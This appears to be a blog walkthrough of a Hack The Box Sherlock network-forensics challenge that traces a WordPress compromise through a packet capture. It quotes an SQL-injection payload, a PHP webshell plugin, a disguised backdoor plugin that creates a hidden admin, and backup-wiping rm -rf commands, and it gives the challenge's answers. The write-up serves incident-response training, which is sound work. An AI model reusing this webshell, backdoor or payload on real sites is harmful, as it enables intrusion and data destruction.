---
title: "HTB Sherlock: RouteCause"
date: 2026-12-06
draft: false
platform: "HTB Sherlock"
aliases: ["/sherlocks/htb-routecause/"]
description: "Walkthrough for HTB Sherlock RouteCause (Easy, DFIR / Network Forensics). Full WordPress compromise in 20 minutes traced through a plain-HTTP capture. Chain: unauthenticated SQL injection via REST batch API (CVE-2026-63030 + CVE-2026-60137) → webshell plugin → hidden backdoor admin → vulnerable Career Section plugin (CVE-2026-6271) → mu-plugins hider → backup destruction."
tags: ["HackTheBox", "DFIR", "Easy", "NetworkForensics", "PCAP", "WordPress", "SQLInjection", "Webshell", "Wireshark", "tshark", "CVE-2026-63030", "CVE-2026-60137", "CVE-2026-6271", "sherlocks"]
categories: ["HTB Sherlocks"]
---

{{< lead >}}
Walkthrough for **RouteCause** on Hack The Box Sherlocks. **Easy** difficulty, **DFIR / Network Forensics**. A single 33,059-packet HTTP capture of `medicare.com.np` (WordPress 7.0.1, healthcare provider). The attacker at `176.107.185.250` chains two WordPress core CVEs to get an unauthenticated admin, uploads a webshell plugin, plants a hidden backdoor admin, installs a vulnerable plugin for a second login-free entry point, hides persistence in `mu-plugins`, and destroys the UpdraftPlus backups — all in plain HTTP.
{{< /lead >}}

{{< badge >}}HackTheBox{{< /badge >}}
{{< badge >}}DFIR{{< /badge >}}
{{< badge >}}Easy{{< /badge >}}

---

## 🗺️ Sherlock Info

| Field | Value |
|-------|-------|
| **Name** | RouteCause |
| **Category** | DFIR / Network Forensics |
| **Difficulty** | Easy |
| **Evidence** | `routecause.pcap` (33,059 packets, plain HTTP) |
| **SHA256** | `90fd20ea95a3133bae7ae1ad2b50610656b9bc37502773de4ef545ab03de8cc3` |
| **Target** | `medicare.com.np` (WordPress 7.0.1, healthcare provider) |
| **Attacker IP** | `176.107.185.250` |
| **Techniques** | Web enumeration · unauthenticated SQLi · webshell plugin · hidden backdoor admin · vulnerable plugin · `mu-plugins` persistence · backup destruction |

---

## 1. Scenario and Method

A healthcare website was fully compromised and backdoored in roughly 20 minutes. All traffic is **plain HTTP**, so the complete attack (requests, passwords, uploaded files) is readable directly in the capture.

```bash
sha256sum routecause.pcap
tshark -r routecause.pcap -q -z io,phs
tshark -r routecause.pcap -Y http.request -T fields \
  -e ip.src -e http.host -e http.user_agent | sort | uniq -c | sort -rn
```

The attacker uses **four distinct User-Agents** — one per phase:

| User-Agent | Requests | Phase |
|------------|----------|-------|
| `Mozilla/5.0 (X11; Linux x86_64; rv:140.0) … Firefox/140.0` | 436 | Manual browser activity |
| `Mozilla/5.0 (X11; U; Linux i686; en-US; rv:1.9.1.16) Gecko/20120421 Gecko Firefox/11.0` | 178 | **Enumeration tool** |
| `wp2shell` | 81 | **Exploit tool** |
| `WordPress/7.0.1; http://medicare.com.np/` | 1 | Site itself (update check) |

> 💡 **Method:** Follow the User-Agent changes — each phase switch marks a new tool and a new objective. All times are **UTC**, date `2026-07-30`.

---

## 2. Reconnaissance (Tasks 1-3)

### 2.1 Task 1: Attacker IP

All malicious traffic originates from one address to the web server `172.18.0.3`.

✅ **Answer:** `176.107.185.250`

### 2.2 Task 2: User-Agent of the enumeration tool

At 19:09:44 the User-Agent switches to an ancient Firefox 11 string from 2012 — impossible on a system running in 2026. It immediately starts firing hundreds of requests for predictable names like `/wp-configbak` — a classic wordlist scan.

✅ **Answer:** `Mozilla/5.0 (X11; U; Linux i686; en-US; rv:1.9.1.16) Gecko/20120421 Gecko Firefox/11.0`

### 2.3 Task 3: Start of the enumeration

```bash
tshark -r routecause.pcap -Y 'http.user_agent contains "rv:1.9"' \
  -T fields -e frame.time_utc -e http.request.uri | head -1
```

```
Jul 30, 2026 19:09:44.438925 UTC   GET /
```

The whole scan completes in about 6 seconds. Before 19:09:44 the attacker only opened the home page with the real browser.

✅ **Answer:** `2026-07-30 19:09:44` UTC

---

## 3. Exploitation of WordPress Core (Tasks 4-8)

### 3.1 Task 4: User-Agent of the exploit tool

At 19:11:01, immediately after the scan, a new User-Agent appears. The tool announces itself by name.

✅ **Answer:** `wp2shell`

### 3.2 Task 5: API endpoint abused

The tool sends `POST /?rest_route=/batch/v1` repeatedly (18 requests) with deeply nested JSON:

```json
{"requests": [
  {"method": "POST", "path": "///"},
  {"method": "POST", "path": "/wp/v2/posts", "body": {"requests": [
     {"method": "POST", "path": "///"},
     {"method": "GET",  "path": "/wp/v2/posts/999999?author_exclude=0) UNION SELECT ..."}
  ]}}
]}
```

The REST batch endpoint requires no authentication. The nested paths confuse its internal routing so the `author_exclude` value reaches the database query without sanitisation — unauthenticated SQL injection.

✅ **Answer:** `/wp-json/batch/v1` (accessed as `/?rest_route=/batch/v1`)

### 3.3 Task 6: CVEs exploited

This is the public **wp2shell** chain. Two bugs are required together:

| CVE | Description |
|-----|-------------|
| **CVE-2026-63030** | REST batch route confusion — lets an anonymous user reach the vulnerable query path |
| **CVE-2026-60137** | SQL injection in `author__not_in` (`author_exclude`) of `WP_Query` |

Affected: WordPress 6.9.0–6.9.4 and 7.0.0–7.0.1. The site runs 7.0.1 (confirmed by its own update-check frame in the capture: `WordPress/7.0.1`). Fixed in 7.0.2.

✅ **Answer:** `CVE-2026-63030`, `CVE-2026-60137`

### 3.4 Task 7: Temporary admin credentials

The injected SQL enumerates the database step by step (version → db name → tables → user IDs), then inserts a new admin. The same credentials appear immediately in the login request:

```
POST /wp-login.php
log=wp2_bb9ed300485b&pwd=Wp2%2188_r0dvCRWzTvoGK9Cbz
```

(`%21` decodes to `!`)

✅ **Answer:** `wp2_bb9ed300485b` / `Wp2!88_r0dvCRWzTvoGK9Cbz`

### 3.5 Task 8: File uploaded to run commands

With the temporary admin, the tool navigates to `plugin-install.php?tab=upload` and uploads `wp2shell_602a13ff.zip` (563 bytes). Inside is a single PHP file:

```php
/* Plugin Name: wp2shell  Description: Temporary command runner. */
if (hash_equals('371256987160f9071327d99b5eef4723', (string)($_GET['t'] ?? ''))
    && isset($_GET['c'])) {
    echo 'WP2SHELL::' . shell_exec((string)$_GET['c']) . '::END';
}
```

A token `t` gates access; parameter `c` is passed directly to `shell_exec`. First test call at 19:12:58: `…wp2shell_602a13ff.php?t=…&c=pwd`.

> 💡 The tool even has a `delete_user` option to remove its temporary admin afterwards — built-in cleanup.

✅ **Answer:** `wp2shell_602a13ff.php`

---

## 4. Persistence: the Backdoor Plugin (Tasks 9-11)

At 19:14:42 the attacker takes over manually in the browser (Firefox 140), logging in with the same temporary account. At **19:17:34** a second plugin upload follows.

### 4.1 Task 9: Hash of the backdoor file

The upload is `wp-insights-collector.zip`. Carved from the multipart body of frame 18285:

| File | SHA256 |
|------|--------|
| `wp-insights-collector.zip` (uploaded) | `cd00aeba368343bc0a8e612a853b2dea8c2b24e84cc7001b46ee3f1593913431` |
| `wp-insights-collector.php` (inside) | `ae29e0acf2071277f3dbca178895f2602c4d06e42727225aa6a610803393abe4` |

Its code looks like a legitimate analytics plugin but hides a creation trigger and concealment logic:

```php
/* Plugin Name: WP Insights Collector */

if ($_GET['collect'] == 'go') {
    if (!username_exists('wp_insights_user')) {
        $user_id = wp_create_user('wp_insights_user', 'insightsuser@!123');
        $user = new WP_User($user_id);
        $user->set_role('administrator');
    }
}
// + hooks that remove 'wp_insights_user' from the Users page and from count queries
```

✅ **Answer:** `cd00aeba368343bc0a8e612a853b2dea8c2b24e84cc7001b46ee3f1593913431`

> ⚠️ **Note:** If the platform rejects the ZIP hash, try the PHP hash inside: `ae29e0acf2071277f3dbca178895f2602c4d06e42727225aa6a610803393abe4`

### 4.2 Task 10: Credentials of the backdoor account

✅ **Answer:** `wp_insights_user` / `insightsuser@!123`

### 4.3 Task 11: When the backdoor was triggered

The plugin is activated at 19:17:36. The attacker then visits the trigger URL:

```
frame 19072   Jul 30, 2026 19:18:29.594220 UTC   GET /?collect=go
```

✅ **Answer:** `2026-07-30 19:18:29` UTC

---

## 5. Second Entry Point: Career Section Plugin (Tasks 12-14)

### 5.1 Task 12: The flaw introduced on purpose

At 19:18:59 the attacker uploads **`career-section.1.7.zip`** (a real plugin, 118 KB) and activates it. This version has a known unauthenticated file-upload vulnerability: its CV submission handler performs no file-type check, so anyone can upload a PHP file without being logged in.

| CVE | Detail |
|-----|--------|
| **CVE-2026-6271** | Career Section ≤ 1.7, unauthenticated arbitrary file upload (CWE-434), CVSS 9.8. Fixed in 1.8 |

> 💡 **Key finding:** The attacker deliberately installs an **old, known-vulnerable version** to maintain a login-free entry point that survives a password change.

✅ **Answer:** `CVE-2026-6271`

### 5.2 Task 13: Page published to expose the upload form

The plugin adds a `csection` post type with a public application form. The attacker creates and publishes a post:

```
POST /wp-admin/post.php
post_type   = csection
post_title  = Health Care Assistant Needed
post_status = publish   (slug: health-care-assistant-needed)
```

✅ **Answer:** `Health Care Assistant Needed`

### 5.3 Task 14: Final path of the uploaded file

At 19:26:50 the attacker submits the public form and uploads `hider.php` through the CV field:

```
POST /?csection=health-care-assistant-needed
cv  filename="hider.php"  Content-Type: application/x-php
```

`hider.php` is a **must-use plugin hider** — it removes named plugins from the Plugins list for all admins except specified ones, while they keep running. The plugin stores uploads with a timestamp prefix. The attacker then uses the existing webshell to move it:

```
19:29:51  cd /var/www/html/wp-content/uploads/cs_applicant_submission_files
          mv 1785439610_hider.php ../../mu-plugins/hider.php
```

`mu-plugins` loads automatically and never appears in the normal Plugins admin page — the ideal hiding place.

✅ **Answer:** `/var/www/html/wp-content/mu-plugins/hider.php`

---

## 6. Destroying Recovery (Task 15)

The attacker lists `wp-content`, finds the `updraft` folder (the **UpdraftPlus** backup plugin) and wipes the backups. Before that the evidence of the CV upload is also removed:

```
19:31:04  rm -rf cs_applicant_submission_files
19:31:29  cd /var/www/html/wp-content/updraft ; ls
19:31:37  rm -rf backup*                        ← backups destroyed
19:31:54  rm -rf <wp2shell plugin folder>       ← tool cleans itself up
```

> 💡 Without backups, the site owner cannot restore a clean copy. Removing the `wp2shell` plugin at the end conceals the initial entry point from a file-system inspection.

✅ **Answer:** `2026-07-30 19:31:37` UTC

---

## 7. Reconstructed Timeline

| Time (UTC) | Event |
|------------|-------|
| 19:09:44 | Wordlist enumeration starts (Firefox 11 UA) |
| 19:11:01 | `wp2shell` exploit starts; SQL injection via `/batch/v1` |
| 19:12:53 | Temporary admin `wp2_bb9ed300485b` logs in |
| 19:12:55 | `wp2shell_602a13ff.zip` webshell plugin uploaded |
| 19:14:42 | Attacker switches to manual browser activity |
| 19:17:34 | Backdoor plugin `wp-insights-collector.zip` uploaded |
| 19:18:29 | `/?collect=go` creates hidden admin `wp_insights_user` |
| 19:18:59 | Vulnerable `career-section 1.7` installed (CVE-2026-6271) |
| 19:24:43 | "Health Care Assistant Needed" page published |
| 19:26:50 | `hider.php` uploaded via public CV form |
| 19:29:51 | `hider.php` moved to `mu-plugins/` |
| 19:31:04 | Upload folder removed |
| 19:31:37 | UpdraftPlus backups deleted |
| 19:31:54 | `wp2shell` plugin self-deletes |

---

## 8. Summary and Lessons Learned

**Compromise path:**

1. Wordlist scan, then `wp2shell` exploit (CVE-2026-63030 + CVE-2026-60137) gives an unauthenticated admin.
2. Webshell plugin (`wp2shell_602a13ff.zip`) enables remote command execution.
3. Fake analytics plugin (`WP Insights Collector`) creates a hidden admin on demand.
4. Old vulnerable plugin (`Career Section 1.7`, CVE-2026-6271) gives a persistent, login-free entry point.
5. `hider.php` moved to `mu-plugins/` conceals all plugins from admin view.
6. Backups and traces removed.

**What I learned:**

- **Follow the User-Agent changes.** Each phase shift marks a new tool and objective. Filtering by UA in tshark gives an instant map of the attack.
- Plain HTTP lets you **carve uploaded files** from the PCAP body and compute their hashes — identical to what a file-system artefact would give.
- **`mu-plugins` is a blind spot.** Unlike regular plugins it auto-loads silently and does not appear in the admin Plugins page. Any threat-hunting checklist must include it.
- Attackers deliberately **install known-vulnerable software** to maintain a backdoor that survives credential rotations and even WordPress core updates.
- **Off-site, immutable backups** are the last line of defence against destructive attackers.

**Indicators of Compromise:**

| Type | Value |
|------|-------|
| Attacker IP | `176.107.185.250` |
| User-Agents | `wp2shell` · Firefox/11.0 (2012 UA) |
| Accounts | `wp2_bb9ed300485b` · `wp_insights_user` |
| Files | `plugins/wp2shell_602a13ff/` · `plugins/wp-insights-collector/` · `mu-plugins/hider.php` |
| Hash (ZIP) | `cd00aeba368343bc0a8e612a853b2dea8c2b24e84cc7001b46ee3f1593913431` |
| URLs | `/?rest_route=/batch/v1` · `/?collect=go` |
| CVEs | CVE-2026-63030 · CVE-2026-60137 · CVE-2026-6271 |

**Mitigations:**

| Attack vector | Mitigation |
|---------------|------------|
| WordPress core flaws | Enable automatic updates; upgrade to 7.0.2+ |
| Anonymous batch API abuse | WAF rule blocking unauthenticated requests to `/batch/v1` with nested paths |
| Plain HTTP | HTTPS everywhere — passwords and uploaded files must not be in clear text |
| Plugin upload from admin | `DISALLOW_FILE_MODS` in `wp-config.php`; deploy via CI/CD, not the UI |
| Vulnerable plugin | Maintain a plugin inventory; remove unused plugins; alert on new installs |
| PHP in upload folders | Deny PHP execution in `wp-content/uploads` via server config |
| `mu-plugins` blind spot | Monitor `mu-plugins` for unexpected files; alert on additions |
| Hidden user accounts | Audit the user table directly in the database, not only the admin UI |
| Backups on-site | Keep off-site, immutable, tested backups; alert on backup deletion |
